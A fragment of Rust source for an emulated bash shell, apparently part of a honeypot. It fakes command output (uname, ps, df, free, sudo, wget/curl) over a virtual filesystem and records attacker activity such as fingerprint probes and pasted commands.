                                    output.push_str(&format!("bash: {}: {}\n", path, error));
                                    status = 1;
                                }
                                input.clear();
                            } else if matches!(token, Some(Token::Operator(Operator::Pipe))) {
                                input = if pipe_data.is_empty() {
                                    command_output.clone()
                                } else {
                                    pipe_data
                                };
                            } else {
                                let discard =
                                    stderr_redirect.as_deref() == Some("/dev/null") && status != 0;
                                if !discard && !background {
                                    output.push_str(&command_output);
                                }
                                input.clear();
                            }
                            if let Some(path) = stderr_redirect.take()
                                && path != "/dev/null"
                                && status != 0
                            {
                                let path = self.resolve(&path);
                                if let Err(error) = self.fs.write(&path, command_output) {
                                    output.push_str(&format!("bash: {}: {}\n", path, error));
                                    status = 1;
                                }
                            }
                        }
                        words.clear();
                    }
                    if let Some(Token::Operator(operator)) = token
                        && !matches!(
                            operator,
                            Operator::Redirect
                                | Operator::Append
                                | Operator::StderrRedirect
                                | Operator::StderrToStdout
                        )
                    {
                        connector = Some(*operator);
                    }
                    background = matches!(token, Some(Token::Operator(Operator::Background)));
                }
            }
            index += 1;
        }
        if exit {
            self.ended = true;
        }
        ShellOutput {
            text: output,
            exit,
            status,
        }
    }

    pub fn take_executed(&mut self) -> Vec<ExecutedCommand> {
        std::mem::take(&mut self.executed)
    }

    /// The bottomless file at `path`, and how long each of its bytes takes.
    pub(crate) fn loot_file(&self, path: &str) -> Option<(crate::lures::loot::File, Duration)> {
        let loot = self.extras.loot.as_ref()?;
        let file = loot.find(path)?.clone();
        Some((file, loot.pause(1 << 20) / (1 << 20)))
    }

    /// Makes this the shell of a host of the internal network reached
    /// straight from outside, through a tunnel.
    pub fn on_internal_host(mut self, origin: &str, address: IpAddr) -> Self {
        self.origin_host = origin.to_string();
        self.pivot_path = vec![self.hostname.clone()];
        self.local_address = address;
        self
    }

    pub(crate) fn transfer_resolve(&self, path: &str) -> String {
        self.resolve(path)
    }

    pub(crate) fn transfer_entry(&self, path: &str) -> Option<Entry> {
        self.fs.entry(path).cloned()
    }

    pub(crate) fn transfer_read(&self, path: &str) -> Option<String> {
        self.fs.read(path).map(str::to_string)
    }

    pub(crate) fn transfer_list(&self, path: &str) -> Option<Vec<(String, Entry)>> {
        self.fs.list(path)
    }

    pub(crate) fn transfer_write(&mut self, path: &str, bytes: &[u8]) -> Result<(), &'static str> {
        self.fs
            .write(path, String::from_utf8_lossy(bytes).into_owned())
    }

    pub(crate) fn transfer_mkdir(&mut self, path: &str) -> Result<(), &'static str> {
        self.fs.mkdir(path)
    }

    pub(crate) fn transfer_remove(&mut self, path: &str) -> Result<(), &'static str> {
        self.fs.remove(path, false)
    }

    pub(crate) fn transfer_rename(
        &mut self,
        source: &str,
        destination: &str,
    ) -> Result<(), &'static str> {
        self.fs.rename(source, destination)
    }

    pub fn handle_input(&mut self, data: &[u8]) -> (Vec<u8>, bool) {
        let mut response = Vec::new();
        self.interactive = true;
        // Whether this piece of input has added to the line being typed.
        let mut counted = false;
        for &byte in data {
            if self.escape {
                if byte == b'[' || byte == b'O' {
                    continue;
                }
                if (b'@'..=b'~').contains(&byte) {
                    self.escape = false;
                }
                continue;
            }
            let typing = !self.input.is_empty();
            if !matches!(byte, 0x03 | 0x04) && self.active().mode_key(byte, typing) {
                let key = if matches!(byte, b'\r' | b'\n') {
                    String::new()
                } else {
                    char::from(byte).to_string()
                };
                let recorded = self.executed.len();
                let result = self.run_line(&key);
                for command in &mut self.executed[recorded..] {
                    command.pasted = Some(false);
                }
                response.extend_from_slice(&to_terminal_bytes(&result.text));
                response.extend_from_slice(self.prompt().as_bytes());
                continue;
            }
            if matches!(byte, 0x1b | 0x18) {
                let mut pending = std::mem::take(&mut self.input);
                let taken = if byte == 0x1b {
                    self.active().mode_escape(&mut pending).then(String::new)
                } else {
                    self.active().mode_control_x(&mut pending)
                };
                self.input = pending;
                if let Some(text) = taken {
                    response.extend_from_slice(&to_terminal_bytes(&text));
                    if byte == 0x18 {
                        response.extend_from_slice(self.prompt().as_bytes());
                    }
                    continue;
                }
            }
            match byte {
                0x1b => self.escape = true,
                b'\r' | b'\n' => {
                    response.extend_from_slice(b"\r\n");
                    let line = std::mem::take(&mut self.input);
                    // A line that arrives whole, newline and all, was pasted
                    // or written by a program; typed ones come in pieces.
                    let pasted = counted && self.line_chunks == 1;
                    self.line_chunks = 0;
                    counted = false;
                    let recorded = self.executed.len();
                    let result = self.run_line(&line);
                    for command in &mut self.executed[recorded..] {
                        command.pasted = Some(pasted);
                    }
                    response.extend_from_slice(&to_terminal_bytes(&result.text));
                    if result.exit {
                        return (response, true);
                    }
                    response.extend_from_slice(self.prompt().as_bytes());
                }
                0x03 => {
                    self.input.clear();
                    self.line_chunks = 0;
                    let said = self.interrupt_game();
                    response.extend_from_slice(b"^C\r\n");
                    response.extend_from_slice(&to_terminal_bytes(&said));
                    response.extend_from_slice(self.prompt().as_bytes());
                }
                0x04 => {
                    if self.input.is_empty()
                        && let Some(text) = self.leave_inner()
                    {
                        // Only the game or the login in front is left.
                        response.extend_from_slice(&to_terminal_bytes(&text));
                        response.extend_from_slice(self.prompt().as_bytes());
                    } else if self.input.is_empty() {
                        response.extend_from_slice(b"logout\r\n");
                        self.ended = true;
                        return (response, true);
                    }
                }
                0x08 | 0x7f => {
                    if self.input.pop().is_some() {
                        response.extend_from_slice(b"\x08 \x08");
                    }
                }
                0x20..=0x7e => {
                    if !counted {
                        self.line_chunks = self.line_chunks.saturating_add(1);
                        counted = true;
                    }
                    self.input.push(char::from(byte));
                    if !self.active().mode_silent() {
                        response.push(byte);
                    }
                }
                _ => {}
            }
        }
        (response, self.ended)
    }

    /// Stops the game at the prompt, on whichever host it is being played.
    fn interrupt_game(&mut self) -> String {
        match self.remote.as_mut() {
            Some(remote) => remote.interrupt_game(),
            None => {
                self.play = None;
                self.mode_interrupt()
            }
        }
    }

    /// The shell input is going to: this one, or the innermost login.
    fn active(&mut self) -> &mut Shell {
        match self.remote {
            Some(ref mut remote) => remote.active(),
            None => self,
        }
    }

    fn resolve(&self, path: &str) -> String {
        self.fs.resolve(&self.cwd, path, &self.home)
    }

    fn run_command(&mut self, args: &[String], stdin: &str, depth: usize) -> ShellOutput {
        if let Some(name) = args
            .first()
            .and_then(|command| system_command_name(command))
        {
            let mut normalized = args.to_vec();
            normalized[0] = name.to_string();
            return self.run_command(&normalized, stdin, depth);
        }
        if let Some(probe) = fingerprint_probe(args) {
            self.line_fields
                .entry("fingerprint_probe")
                .or_insert_with(|| Value::from(probe));
        }
        if let Some(output) = self.run_canary_command(args) {
            return output;
        }
        if let Some(output) = self.run_game_command(args, stdin) {
            return output;
        }
        if let Some(output) = self.run_extra(args, stdin, depth) {
            return output;
        }
        if let Some(network) = self.extras.network.clone() {
            match args[0].as_str() {
                "ssh" => return self.ssh_command(&network, args),
                "scp" => return self.scp_command(&network, args),
                "ping" => return self.ping_command(&network, args),
                _ => {}
            }
        }
        let command = args[0].as_str();
        let mut output = String::new();
        let mut status = 0;
        match command {
            "pwd" => output.push_str(&format!("{}\n", self.cwd)),
            "whoami" => output.push_str(&format!("{}\n", self.username)),
            "id" => {
                let (uid, group) = match self.username.as_str() {
                    "root" => (0, "root"),
                    "www-data" => (33, "www-data"),
                    _ => (1000, "ubuntu"),
                };
                output.push_str(&format!("uid={}({}) gid={}({}) groups={}({})\n", uid, self.username, uid, group, uid, group));
            }
            "hostname" => match args.get(1).map(String::as_str) {
                Some("-I" | "-i" | "--all-ip-addresses" | "--ip-address") => {
                    output.push_str(&format!("{} \n", self.local_address));
                }
                Some("-f" | "--fqdn" | "-A") if !self.pivot_path.is_empty() => {
                    let domain = self.extras.network.as_ref().map_or("", |network| network.domain());
                    output.push_str(&format!("{}.{}\n", self.hostname, domain.trim_start_matches('.')));
                }
                _ => output.push_str(&format!("{}\n", self.hostname)),
            },
            "uname" => {
                let current_persona = persona::get();
                let mut selected = [false; 8];
                let mut all = false;
                for arg in args.iter().skip(1) {
                    match arg.as_str() {
                        "-a" | "--all" => all = true,
                        "--kernel-name" => selected[0] = true,
                        "--nodename" => selected[1] = true,
                        "--kernel-release" => selected[2] = true,
                        "--kernel-version" => selected[3] = true,
                        "--machine" => selected[4] = true,
                        "--processor" => selected[5] = true,
                        "--hardware-platform" => selected[6] = true,
                        "--operating-system" => selected[7] = true,
                        _ => {
                            if let Some(flags) = arg.strip_prefix('-') {
                                for flag in flags.chars() {
                                    let index = match flag {
                                        's' => Some(0),
                                        'n' => Some(1),
                                        'r' => Some(2),
                                        'v' => Some(3),
                                        'm' => Some(4),
                                        'p' => Some(5),
                                        'i' => Some(6),
                                        'o' => Some(7),
                                        _ => None,
                                    };
                                    if let Some(index) = index {
                                        selected[index] = true;
                                    }
                                }
                            }
                        }
                    }
                }
                if all {
                    selected.fill(true);
                }
                if !selected.into_iter().any(|enabled| enabled) {
                    selected[0] = true;
                }
                let values = [
                    "Linux".to_string(),
                    self.hostname.clone(),
                    current_persona.kernel.clone(),
                    format!("#1-{} SMP PREEMPT_DYNAMIC", current_persona.os_name),
                    "x86_64".to_string(),
                    "x86_64".to_string(),
                    "x86_64".to_string(),
                    "GNU/Linux".to_string(),
                ];
                let result = values
                    .iter()
                    .zip(selected)
                    .filter_map(|(value, enabled)| enabled.then_some(value.as_str()))
                    .collect::<Vec<_>>()
                    .join(" ")
                    + "\n";
                output.push_str(&result);
            }
            "ls" => output.push_str(&self.ls(&args[1..])),
            "cd" => {
                let target = args.get(1).map_or(self.home.clone(), |path| self.resolve(path));
                if matches!(self.fs.entry(&target), Some(Entry::Directory)) {
                    self.cwd = target;
                    self.set_env("PWD", &self.cwd.clone());
                } else {
                    output.push_str(&format!("bash: cd: {}: No such file or directory\n", args.get(1).map_or("", String::as_str)));
                    status = 1;
                }
            }
            "cat" => {
                let paths: Vec<&String> = args[1..].iter().filter(|arg| !arg.starts_with('-')).collect();
                if paths.is_empty() {
                    output.push_str(stdin);
                } else {
                    for path in paths {
                        let path = self.resolve(path);
                        self.materialize_canary_file(&path);
                        self.note_game_file(&path, false);
                        match self.fs.read(&path) {
                            Some(contents) => output.push_str(contents),
                            None => {
                                output.push_str(&format!("cat: {}: No such file or directory\n", path));
                                status = 1;
                            }
                        }
                    }
                }
            }
            "md5sum" | "sha1sum" | "sha256sum" => {
                status = self.checksum_command(command, &args[1..], stdin, &mut output);
            }
            "sleep" => match parse_sleep_duration(args.get(1).map(String::as_str)) {
                Some(delay) if args.len() == 2 => {
                    self.delay = self.delay.saturating_add(delay).min(Duration::from_secs(300));
                }
                _ => {
                    output.push_str("sleep: missing operand or invalid time interval\n");
                    status = 1;
                }
            },
            "busybox" => {
                if let Some(banner) = persona::get().busybox_banner() {
                    if args.len() == 1 {
                        output.push_str(banner);
                        output.push_str(
                            "\n\nUsage: busybox [function [arguments]...]\n   or: [function] [arguments]...\n\n",
                        );
                    } else {
                        let applet = args[1].rsplit('/').next().unwrap_or(&args[1]);
                        if is_busybox_applet(applet) {
                            let mut applet_args = args[1..].to_vec();
                            applet_args[0] = applet.to_string();
                            let result = self.run_command(&applet_args, stdin, depth + 1);
                            output.push_str(&result.text);
                            status = result.status;
                        } else {
                            output.push_str(&format!("{applet}: applet not found\n"));
                            status = 127;
                        }
                    }
                } else {
                    output.push_str("bash: busybox: command not found\n");
                    status = 127;
                }
            }
            "head" | "tail" | "grep" | "egrep" | "fgrep" | "wc" => {
                status = self.filter_command(command, &args[1..], stdin, &mut output);
            }
            "echo" => {
                output.push_str(&echo_output(&args[1..]));
            }
            "ps" => {
                let extras = self.visible_processes();
                output.push_str(&if args.iter().any(|arg| arg == "-ef" || arg == "-e" || arg == "-f") {
                    procs::ps_ef_for_session(self.web_server, &extras, self.ages())
                } else {
                    procs::ps_aux_for_session(self.web_server, &extras, self.ages())
                });
            }
            "top" => output.push_str(&procs::top_for_session(
                self.web_server,
                &self.visible_processes(),
                self.ages(),
                if self.gpu.is_some() { 524_288 } else { 2_000 },
            )),
            "uptime" => output.push_str(&self.uptime_output()),
            "date" => output.push_str(&date_output(&args[1..])),
            "w" => output.push_str(&format!(
                "{}\nUSER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\n{:<8} pts/0    {:<16} {}    0.00s  0.02s  0.00s -bash\n",
                self.uptime_output().trim_end(), self.username, self.peer_address, clock_time()
            )),
            "free" => output.push_str(&self.free_output(&args[1..])),
            "nvidia-smi" => match &self.gpu {
                Some(gpu) => {
                    output.push_str(&gpu.nvidia_smi(&args[1..]));
                    for (pid, command) in self.visible_processes() {
                        output.push_str(&format!("    {pid}  N/A  N/A  {command}\n"));
                    }
                }
                None => {
                    output.push_str("bash: nvidia-smi: command not found\n");
                    status = 127;
                }
            },
            "lspci" => {
                if let Some(gpu) = &self.gpu {
                    output.push_str(&gpu.lspci());
                }
            }
            "nvcc" => match &self.gpu {
                Some(gpu) => output.push_str(&gpu.nvcc_version()),
                None => {
                    output.push_str("bash: nvcc: command not found\n");
                    status = 127;
                }
            },
            "df" => output.push_str(&self.df_output(&args[1..])),
            "ifconfig" => output.push_str(&self.ifconfig_output()),
            "ip" => output.push_str(&self.ip_output(&args[1..])),
            "nproc" => output.push_str(if self.gpu.is_some() { "64\n" } else { "2\n" }),
            "lscpu" => output.push_str(&self.lscpu_output()),
            "arch" => output.push_str("x86_64\n"),
            "which" | "type" => output.push_str(&self.which_output(&args[1..], command)),
            "command" if args.get(1).is_some_and(|arg| arg == "-v") => {
                output.push_str(&self.which_output(&args[2..], "command"));
            }
            "printf" => output.push_str(&printf_output(&args[1..])),
            "chmod" => status = self.chmod_command(&args[1..], &mut output),
            "cp" => status = self.copy_command(&args[1..], &mut output, false),
            "mv" => status = self.copy_command(&args[1..], &mut output, true),
            "tar" => status = self.tar_command(&args[1..], &mut output),
            "base64" => {
                let value = args[1..].iter().find(|arg| !arg.starts_with('-'));
                let encoded = value
                    .and_then(|path| self.fs.read(&self.resolve(path)))
                    .unwrap_or(stdin);
                if args.iter().any(|arg| arg == "-d" || arg == "--decode") {
                    match decode_base64(encoded.trim()) {
                        Some(bytes) => output.push_str(&String::from_utf8_lossy(&bytes)),
                        None => {
                            output.push_str("base64: invalid input\n");
                            status = 1;
                        }
                    }
                } else {
                    output.push_str(&crate::services::web::base64_encode(encoded.as_bytes()));
                    output.push('\n');
                }
            }
            "pgrep" | "pkill" | "kill" | "killall" => {
                status = self.process_command(command, &args[1..], &mut output);
            }
            "crontab" => status = self.crontab_command(&args[1..], stdin, &mut output),
            "systemctl" => output.push_str(&self.systemctl_output(&args[1..])),
            "nohup" => {
                if args.len() > 1 {
                    let result = self.run_command(&args[1..], stdin, depth + 1);
                    status = result.status;
                }
            }
            "python3" | "python" | "perl" => {
                if args.len() == 1 {
                    output.push_str("Python 3.12.3\n");
                }
            }
            "sh" | "bash" => {
                if args.get(1).is_some_and(|arg| arg == "-c" || arg == "-ec" || arg == "-xe") {
                    let script = args[2..].join(" ");
                    let result = self.run_script(&script, depth + 1);
                    output.push_str(&result.text);
                    status = result.status;
                } else if let Some(path) = args.get(1) {
                    let result = self.run_file(path, &args[2..], depth + 1, true);
                    output.push_str(&result.text);
                    status = result.status;
                } else if !stdin.is_empty() {
                    let result = self.run_script(stdin, depth + 1);
                    output.push_str(&result.text);
                    status = result.status;
                }
            }
            "env" => {
                for (key, value) in &self.env { output.push_str(&format!("{key}={value}\n")); }
            }
            "history" => {
                for (index, line) in self.history.iter().enumerate() {
                    output.push_str(&format!(" {:>4}  {}\n", index + 1, line));
                }
            }
            "mkdir" => {
                let recursive = args.iter().any(|arg| arg == "-p");
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    let result = if recursive { self.mkdir_all(&path) } else { self.fs.mkdir(&path) };
                    if let Err(error) = result {
                        output.push_str(&format!("mkdir: cannot create directory '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "touch" => {
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    if let Err(error) = self.fs.touch(&path) {
                        output.push_str(&format!("touch: cannot touch '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "rm" => {
                let recursive = args.iter().any(|arg| arg == "-r" || arg == "-rf" || arg == "-fr");
                let force = args.iter().any(|arg| arg == "-f" || arg == "-rf" || arg == "-fr");
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    if let Err(error) = self.fs.remove(&path, recursive)
                        && (!force || error != "No such file or directory")
                    {
                        output.push_str(&format!("rm: cannot remove '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "wget" | "curl" => {
                let result = download::run(command, &args[1..], &self.cwd, &self.home, &mut self.fs);
                output.push_str(&result.output);
                status = result.status;
                self.pending_pipe_data = result.pipe_data;
                for download in &result.downloads {
                    if let Some(path) = download.output_path.as_ref() {
                        self.download_sources.insert(path.clone(), download.url.clone());
                    }
                }
                self.pending_downloads.extend(result.downloads);
            }
            "sudo" if args[1..].iter().any(|arg| matches!(arg.as_str(), "-l" | "-ll" | "--list" | "-V" | "--version" | "-v" | "-k" | "-K")) => {
                if args[1..].iter().any(|arg| arg.starts_with("-l") || arg == "--list") {
                    output.push_str(&format!(
                        "Matching Defaults entries for {user} on {host}:\n    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin, use_pty\n\nUser {user} may run the following commands on {host}:\n    (ALL : ALL) ALL\n",
                        user = self.username,
                        host = self.hostname
                    ));
                } else if args[1..].iter().any(|arg| arg == "-V" || arg == "--version") {
                    output.push_str("Sudo version 1.9.15p5\nSudoers policy plugin version 1.9.15p5\nSudoers file grammar version 50\nSudoers I/O plugin version 1.9.15p5\n");
                }
            }
            "sudo" | "su" => {
                // sudo's own options are not the command.
                let mut skip = 1;
                if command == "sudo" {
                    while let Some(arg) = args.get(skip) {
                        match arg.as_str() {
                            "-u" | "-g" | "-p" | "-C" | "-D" | "-h" | "-r" | "-t" | "-T" | "-U" => skip += 2,
                            "--" => {
                                skip += 1;
                                break;
                            }
                            "-n" | "-S" | "-E" | "-H" | "-b" | "-A" | "-P" | "-k" | "--non-interactive" | "--stdin" | "--preserve-env" => skip += 1,
                            _ => break,
                        }
                    }
                }
                let command_args = &args[skip.min(args.len())..];
                let starts_shell = command_args
                    .iter()
                    .any(|arg| matches!(arg.as_str(), "su" | "bash" | "sh"));
                let runs_command = command_args.iter().any(|arg| arg == "-c");
                let become_root = command_args.is_empty()
                    || command_args.iter().any(|arg| matches!(arg.as_str(), "-i" | "-s" | "-"))
                    || (starts_shell && !runs_command);
                if become_root {
                    self.become_root();
                } else {
                    let saved = self.become_root_temporarily();
                    let result = self.run_command(command_args, stdin, depth + 1);
                    self.restore_identity(saved);
                    output.push_str(&result.text);
                    status = result.status;
                }
            }
            "clear" => output.push_str("\x1b[2J\x1b[H"),
            "exit" | "logout" => return ShellOutput { text: String::from("logout\n"), exit: true, status: 0 },
            "true" => {}
            "false" => status = 1,
            "" => {}
            _ => {
                if self.is_path_command(command) {
                    let result = self.run_file(command, &args[1..], depth + 1, false);
                    output.push_str(&result.text);
                    status = result.status;
                } else {
                    output.push_str(&format!("bash: {}: command not found\n", command));
                    status = 127;
                }
            }
        }
        ShellOutput {
            text: output,
            exit: false,
            status,
        }
    }

    fn ls(&self, args: &[String]) -> String {
        let all = args
            .iter()
            .any(|arg| arg == "-a" || arg == "-la" || arg == "-al");
        let path_arg = args
            .iter()
            .find(|arg| !arg.starts_with('-'))
            .map_or(".", String::as_str);
        let path = self.resolve(path_arg);
        if self.fs.read(&path).is_some() {
            return format!("{}\n", path.rsplit('/').next().unwrap_or(&path));
        }
        match self.fs.list(&path) {
            Some(children) => {
                let mut names = Vec::new();
                if all {
                    names.extend([".".to_string(), "..".to_string()]);
                }
                names.extend(children.into_iter().filter_map(|(name, entry)| {
                    if !all && name.starts_with('.') {
                        return None;
                    }
                    let suffix = if matches!(entry, Entry::Directory) {
                        "/"
                    } else {
                        ""
                    };
                    Some(format!("{name}{suffix}"))
                }));
                if all {
                    format!("total {}\n{}\n", names.len(), names.join("  "))
                } else {
                    format!("{}\n", names.join("  "))
                }
            }
            None => format!("ls: cannot access '{}': No such file or directory\n", path),
        }
    }

    fn mkdir_all(&mut self, path: &str) -> Result<(), &'static str> {
        let mut current = String::new();
        for part in path.split('/').filter(|part| !part.is_empty()) {
            current.push('/');
            current.push_str(part);
            if self.fs.entry(&current).is_none() {
                self.fs.mkdir(&current)?;
            }
        }
        Ok(())
    }

    fn set_env(&mut self, key: &str, value: &str) {
        if let Some((_, current)) = self.env.iter_mut().find(|(name, _)| name == key) {
            *current = value.to_string();
        }
    }

    fn uptime_seconds(&self) -> u64 {
        host_uptime_seconds(&self.hostname)
    }

    fn ages(&self) -> procs::Ages {
        procs::Ages {
            host: self.uptime_seconds(),
            session: self.started.elapsed().as_secs(),
        }
    }

    fn uptime_output(&self) -> String {
        format!(
            " {} up {},  1 user,  load average: 0.02, 0.04, 0.01\n",
            clock_time(),
            procs::uptime_span(self.uptime_seconds())
        )
    }

    fn visible_processes(&self) -> Vec<(u32, String)> {
        self.fake_processes
            .iter()
            .filter(|(pid, _)| !self.killed_processes.contains(pid))
            .cloned()
            .collect()
    }

    fn free_output(&self, args: &[String]) -> String {
        let total_kb = if self.gpu.is_some() {
            536_870_912u64
        } else {
            2_048_000
        };
        let used_kb = if self.gpu.is_some() {
            66_870_912
        } else {
            594_000
        };
        let free_kb = if self.gpu.is_some() {
            395_000_000
        } else {
            712_000
        };
        let cache_kb = total_kb.saturating_sub(used_kb + free_kb);
        let available_kb = used_kb.saturating_add(cache_kb);
        let scale = if args
            .iter()
            .any(|arg| matches!(arg.as_str(), "-h" | "--human" | "-g" | "--giga"))
        {
            1_048_576.0
        } else if args.iter().any(|arg| arg == "-m" || arg == "--mega") {
            1_024.0
        } else {
            1.0
        };
        let formatter = |value: u64| {
            let scaled = value as f64 / scale;
            if scale == 1_048_576.0 && args.iter().any(|arg| arg == "-h" || arg == "--human") {
                format!("{scaled:.1}Gi")
            } else {
                format!("{scaled:.0}")
            }
        };
        format!(
            "               total        used        free      shared  buff/cache   available\nMem: {:>12} {:>11} {:>11} {:>11} {:>11} {:>11}\nSwap: {:>12} {:>11} {:>11}\n",
            formatter(total_kb),
            formatter(used_kb),
            formatter(free_kb),
            formatter(12_000),
            formatter(cache_kb),
            formatter(available_kb),
            formatter(0),
            formatter(0),
            formatter(0)
        )
    }

    fn df_output(&self, args: &[String]) -> String {
        let total_kb = if self.gpu.is_some() {
            2_147_483_648u64
        } else {
            8_123_456
        };
        let used_kb = if self.gpu.is_some() {
            234_567_890
        } else {
            234_567
        };
        let human = args
            .iter()
            .any(|arg| arg == "-h" || arg == "--human-readable");
        let block = if human || args.iter().any(|arg| arg == "-g" || arg == "-BG") {
            1_048_576.0
        } else if args.iter().any(|arg| arg == "-m" || arg == "-BM") {
            1_024.0
        } else {
            1.0
        };
        let free = total_kb.saturating_sub(used_kb);
        let percent = used_kb.saturating_mul(100) / total_kb.max(1);
        let size = |value: u64| {
            let amount = value as f64 / block;
            if human {
                if amount >= 1_024.0 {
                    format!("{:.1}T", amount / 1_024.0)
                } else {
                    format!("{amount:.1}G")
                }
            } else {
                format!("{amount:.0}")
            }
        };
        let header = if human {
            "Filesystem      Size  Used Avail Use% Mounted on"
        } else if args.iter().any(|arg| arg == "-m" || arg == "-BM") {
            "Filesystem     1M-blocks    Used Available Use% Mounted on"
        } else if args.iter().any(|arg| arg == "-g" || arg == "-BG") {
            "Filesystem     1G-blocks    Used Available Use% Mounted on"
        } else {
            "Filesystem     1K-blocks    Used Available Use% Mounted on"
        };
        format!(
            "{header}\n/dev/vda1       {:>10} {:>9} {:>9} {:>3}% /\ntmpfs             1024000         0   1024000   0% /dev/shm\n",
            size(total_kb),
            size(used_kb),
            size(free),
            percent
        )
    }

    fn ifconfig_output(&self) -> String {
        let addr = self.local_address.to_string();
        let netmask = if self.local_address.is_ipv4() {
            "255.255.255.0"
        } else {
            "ffff:ffff:ffff:ffff::"
        };
        format!(
            "lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n        inet 127.0.0.1  netmask 255.0.0.0\neth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet {addr}  netmask {netmask}\n"
        )
    }

    fn ip_output(&self, args: &[String]) -> String {
        let subcommand = args.first().map_or("", String::as_str);
        if subcommand == "route" || args.get(1).is_some_and(|arg| arg == "route") {
            let gateway = match self.local_address {
                IpAddr::V4(address) => format!(
                    "{}.{}.{}.1",
                    address.octets()[0],
                    address.octets()[1],
                    address.octets()[2]
                ),
                IpAddr::V6(_) => "fe80::1".into(),
            };
            return format!(
                "default via {gateway} dev eth0 proto dhcp src {} metric 100\n",
                self.local_address
            );
        }
        if matches!(subcommand, "a" | "addr" | "address")
            || args
                .get(1)
                .is_some_and(|arg| matches!(arg.as_str(), "a" | "addr" | "address"))
        {
            let family = if self.local_address.is_ipv4() {
                format!("inet {}/24", self.local_address)
            } else {
                format!("inet6 {}/64", self.local_address)
            };
            return format!(
                "1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000\n    inet 127.0.0.1/8 scope host lo\n       valid_lft forever preferred_lft forever\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000\n    {family} scope global eth0\n       valid_lft forever preferred_lft forever\n"
            );
        }
        format!("{}\n", self.local_address)
    }

    fn lscpu_output(&self) -> String {
        let cpus = if self.gpu.is_some() { 64 } else { 2 };
        format!(
            "Architecture:                            x86_64\nCPU op-mode(s):                          32-bit, 64-bit\nCPU(s):                                  {cpus}\nOn-line CPU(s) list:                     0-{}\nVendor ID:                               GenuineIntel\nModel name:                              Intel(R) Xeon(R) Platinum 8488C\nThread(s) per core:                      2\nCore(s) per socket:                     {}\nSocket(s):                               1\n",
            cpus - 1,
            cpus / 2
        )
    }

    fn which_output(&self, args: &[String], caller: &str) -> String {
        let mut output = String::new();
        for name in args.iter().filter(|arg| !arg.starts_with('-')) {
            let path = match name.as_str() {
                "sh" => Some("/usr/bin/sh"),
                "bash" => Some("/usr/bin/bash"),
                "busybox" => Some("/usr/bin/busybox"),
                "wget" => Some("/usr/bin/wget"),
                "curl" => Some("/usr/bin/curl"),
                "python3" => Some("/usr/bin/python3"),
                "perl" => Some("/usr/bin/perl"),
                "nvidia-smi" if self.gpu.is_some() => Some("/usr/bin/nvidia-smi"),
                "nvcc" if self.gpu.is_some() => Some("/usr/local/cuda/bin/nvcc"),
                "ls" | "cat" | "echo" | "chmod" | "cp" | "mv" | "rm" | "mkdir" | "touch"
                | "tar" | "base64" | "ps" | "top" | "df" | "free" | "ip" | "ifconfig" | "nproc"
                | "lscpu" | "arch" | "systemctl" | "crontab" | "grep" | "head" | "tail" | "wc"
                | "printf" | "env" | "uname" | "hostname" | "id" | "whoami" | "which" | "sed"
                | "date" | "uptime" | "find" | "sleep" | "true" | "false" | "kill" | "pkill"
                | "killall" | "pgrep" | "md5sum" | "sha1sum" | "sha256sum" | "sudo" | "su" => {
                    Some("/usr/bin/")
                }
                "ssh" | "scp" | "ping" if self.extras.network.is_some() => Some("/usr/bin/"),
                "ladder" | "burrow" | "tumbler" if self.extras.games.is_some() => {
                    Some("/usr/games/")
                }
                _ => None,
            };
            if let Some(path) = path {
                let resolved = if path.ends_with('/') {
                    format!("{path}{name}")
                } else {
                    path.to_string()
                };
                if caller == "type" {
                    output.push_str(&format!("{name} is {resolved}\n"));
                } else {
                    output.push_str(&format!("{resolved}\n"));
                }
            } else if caller == "type" {
                output.push_str(&format!("bash: type: {name}: not found\n"));
            }
        }
        output
    }

    fn checksum_command(
        &self,
        command: &str,
        args: &[String],
        stdin: &str,
        output: &mut String,
    ) -> u32 {
        let files = args
            .iter()
            .filter(|arg| !arg.starts_with('-'))
            .map(String::as_str)
            .collect::<Vec<_>>();
        let files = if files.is_empty() { vec!["-"] } else { files };
        let mut status = 0;
        for file in files {
            let contents = if file == "-" {
                Some(stdin)
            } else {
                self.fs.read(&self.resolve(file))
            };
            let Some(contents) = contents else {
                output.push_str(&format!("{command}: {file}: No such file or directory\n"));
                status = 1;
                continue;
            };
            let bytes = contents.as_bytes();
            let checksum = match command {
                "md5sum" => format!("{:x}", md5::compute(bytes)),
                "sha1sum" => digest_hex(digest(&SHA1_FOR_LEGACY_USE_ONLY, bytes).as_ref()),
                "sha256sum" => digest_hex(digest(&SHA256, bytes).as_ref()),
                _ => String::new(),
            };
            output.push_str(&format!("{checksum}  {file}\n"));
        }
        status
    }

    fn chmod_command(&self, args: &[String], output: &mut String) -> u32 {
        let paths: Vec<_> = args
            .iter()
            .filter(|arg| !arg.starts_with('-') && !is_mode(arg))
            .collect();
        let mut status = 0;
        for path in paths {
            let path = self.resolve(path);
            if self.fs.entry(&path).is_none() {
                output.push_str(&format!(
                    "chmod: cannot access '{}': No such file or directory\n",
                    path
                ));
                status = 1;
            }
        }
        status
    }

    fn copy_command(&mut self, args: &[String], output: &mut String, remove_source: bool) -> u32 {
        let paths: Vec<_> = args.iter().filter(|arg| !arg.starts_with('-')).collect();
        if paths.len() < 2 {
            output.push_str(if remove_source {
                "mv: missing destination file operand\n"
            } else {
                "cp: missing destination file operand\n"
            });
            return 1;
        }
        let source = self.resolve(paths[0]);
        let mut destination = self.resolve(paths[1]);
        if let Some(Entry::Directory) = self.fs.entry(&destination) {
            destination = format!(
                "{}/{}",
                destination.trim_end_matches('/'),
                source.rsplit('/').next().unwrap_or("file")
            );
        }
        let Some(contents) = self.fs.read(&source).map(str::to_string) else {
